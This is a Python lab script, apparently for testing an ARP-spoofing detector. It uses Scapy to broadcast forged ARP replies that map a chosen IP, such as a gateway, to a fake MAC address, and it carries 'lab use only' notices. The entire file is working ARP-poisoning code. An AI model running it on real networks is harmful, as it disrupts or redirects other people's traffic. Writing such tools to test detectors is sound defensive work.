#!/usr/bin/env python3
"""
ARP Spoof Simulator — FOR TESTING & EDUCATION ONLY
====================================================
Sends crafted ARP replies to simulate a spoofing attack so you can
verify your detector is working.

ETHICAL NOTICE: Use ONLY in isolated lab networks you control.
Never run against real networks without explicit permission.

Usage:
    sudo python arp_spoof_test.py --target-ip 192.168.1.10 \
                                  --spoof-ip  192.168.1.1  \
                                  --iface     eth0
"""

import sys
import time
import argparse

try:
    from scapy.all import ARP, Ether, sendp, get_if_hwaddr
except ImportError:
    print("[ERROR] Scapy not installed. Run: pip install scapy")
    sys.exit(1)

try:
    from colorama import Fore, Style, init
    init(autoreset=True)
except ImportError:
    class Fore:
        RED = YELLOW = CYAN = GREEN = ""
    class Style:
        BRIGHT = RESET_ALL = ""


def build_arp_packet(iface: str, target_ip: str, spoof_ip: str,
                     fake_mac: str) -> Ether:
    """Build a gratuitous ARP reply mapping spoof_ip → fake_mac."""
    try:
        src_mac = get_if_hwaddr(iface)
    except Exception:
        src_mac = fake_mac

    arp = ARP(
        op=2,          # ARP reply
        psrc=spoof_ip, # claim to be the gateway / victim
        hwsrc=fake_mac,
        pdst=target_ip,
        hwdst="ff:ff:ff:ff:ff:ff"
    )
    frame = Ether(src=fake_mac, dst="ff:ff:ff:ff:ff:ff") / arp
    return frame


def main():
    p = argparse.ArgumentParser(
        description="ARP Spoof Simulator (Educational / Lab Use Only)"
    )
    p.add_argument("--target-ip", required=True,
                   help="IP of the victim host you're sending the fake ARP to")
    p.add_argument("--spoof-ip",  required=True,
                   help="IP you want to impersonate (e.g. the gateway)")
    p.add_argument("--iface",     default="eth0",
                   help="Network interface to use")
    p.add_argument("--fake-mac",  default="de:ad:be:ef:00:01",
                   help="Fake MAC address to advertise")
    p.add_argument("--count",     type=int, default=5,
                   help="Number of ARP packets to send (default 5)")
    p.add_argument("--interval",  type=float, default=1.0,
                   help="Seconds between packets (default 1.0)")
    args = p.parse_args()

    print(f"""
{Fore.RED}{Style.BRIGHT}╔══════════════════════════════════════╗
║   ARP SPOOF SIMULATOR — LAB USE ONLY ║
╚══════════════════════════════════════╝{Style.RESET_ALL}
{Fore.YELLOW}  Spoof IP  : {args.spoof_ip}
  Fake MAC  : {args.fake_mac}
  Target IP : {args.target_ip}
  Interface : {args.iface}
  Packets   : {args.count}
{Style.RESET_ALL}""")

    pkt = build_arp_packet(args.iface, args.target_ip,
                           args.spoof_ip, args.fake_mac)

    for i in range(1, args.count + 1):
        sendp(pkt, iface=args.iface, verbose=False)
        print(f"{Fore.CYAN}  [{i}/{args.count}] Sent ARP reply: "
              f"{args.spoof_ip} is-at {args.fake_mac}{Style.RESET_ALL}")
        if i < args.count:
            time.sleep(args.interval)

    print(f"\n{Fore.GREEN}  Done. Check your sniffer for ALERT output.{Style.RESET_ALL}\n")


if __name__ == "__main__":
    main()
